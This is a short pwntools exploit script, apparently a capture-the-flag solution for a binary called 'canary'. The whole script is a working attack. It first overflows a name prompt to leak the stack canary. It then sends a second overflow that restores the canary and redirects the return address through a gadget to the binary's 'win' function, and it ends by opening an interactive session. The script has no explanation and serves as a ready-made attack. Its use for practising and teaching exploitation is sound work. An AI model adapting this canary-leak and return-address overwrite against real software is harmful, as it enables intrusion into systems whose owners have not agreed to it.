from pwn import *

exe = ELF('canary', checksec=False)

context.binary = exe

info = lambda msg: log.info(msg)
sla = lambda msg, data: p.sendlineafter(msg, data)
sa = lambda msg, data: p.sendafter(msg, data)
sl = lambda data: p.sendline(data)
s = lambda data: p.send(data)
sln = lambda msg, num: sla(msg, str(num).encode())
sn = lambda msg, num: sa(msg, str(num).encode())


def GDB():
    if not args.REMOTE:
        gdb.attach(p,gdbscript='''


        c    
        ''')
        input()


if args.REMOTE:
    p = remote('')
else:
    p = process(exe.path)

payload = b'A'*(296 + 1)
sa(b'name: ',payload)
p.recvuntil(b'A'*(296 + 1))
canary = u64(b'\0' + p.recv(7))
info("Canary: " + hex(canary))

payload = flat(
    b'A'*(296 - 0x20),
    canary,
    0,
    0x0000000000401453, 
    exe.sym.win,
    )
sa(b'feedback: ',payload)

p.interactive() 